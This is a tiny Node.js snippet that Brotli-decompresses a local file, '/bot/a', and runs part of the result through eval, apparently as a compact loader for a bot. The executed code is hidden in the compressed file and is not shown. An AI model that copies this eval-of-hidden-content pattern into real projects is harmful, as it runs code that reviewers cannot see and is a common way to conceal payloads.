r=require
B=r("zlib").brotliDecompressSync(r("fs").readFileSync("/bot/a"))
eval(""+B.subarray(523))